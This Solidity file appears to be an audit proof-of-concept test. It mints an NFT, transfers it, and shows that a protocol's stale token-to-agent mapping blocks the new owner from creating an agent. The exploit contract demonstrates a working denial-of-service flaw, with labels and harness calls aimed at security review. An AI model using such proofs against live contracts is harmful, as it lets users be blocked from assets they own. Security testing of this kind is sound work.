// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract SimpleNFT_434_L07_r1 {
    mapping(uint256 => address) public ownerOf;

    function mint(address to, uint256 id) external {
        ownerOf[id] = to;
    }

    function transferFrom(address from, address to, uint256 id) external {
        require(ownerOf[id] == from, "not owner");
        ownerOf[id] = to;
    }
}

contract Exploit_434_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        SimpleNFT_434_L07_r1 nft = new SimpleNFT_434_L07_r1();
        blueprint.setNFTContractAddress(address(nft));

        address alice = address(0xA11CE1);
        address bob = address(0xB0B);
        nft.mint(alice, 123);

        bytes32 pid1 = keccak256("pid1");
        bytes32 pid2 = keccak256("pid2");
        string memory prop = "base64Proposal";
        string memory url = "serverURL";

        // Before: Alice legitimately creates an agent using NFT 123.
        vm.prank(alice);
        bool okBefore = _probe(
            "createAgentWithNFT",
            address(blueprint),
            abi.encodeWithSignature(
                "createAgentWithNFT(bytes32,string,address,string,uint256)",
                pid1, prop, address(0), url, uint256(123)
            )
        );
        assertTrue(okBefore, "alice create should succeed");

        // Transfer NFT 123 to Bob.
        vm.prank(alice);
        nft.transferFrom(alice, bob, 123);

        // Diagnostic: the protocol recognizes Bob as the current NFT owner.
        assertTrue(blueprint.checkNFTOwnership(address(nft), 123, bob), "bob should own NFT");

        // After: Bob attempts a fresh agent creation with the same NFT.
        vm.prank(bob);
        bool okAfter = _probe(
            "createAgentWithNFT",
            address(blueprint),
            abi.encodeWithSignature(
                "createAgentWithNFT(bytes32,string,address,string,uint256)",
                pid2, prop, address(0), url, uint256(123)
            )
        );
        assertFalse(okAfter, "bob create should revert due to stale nftTokenIdMap");
    }
}
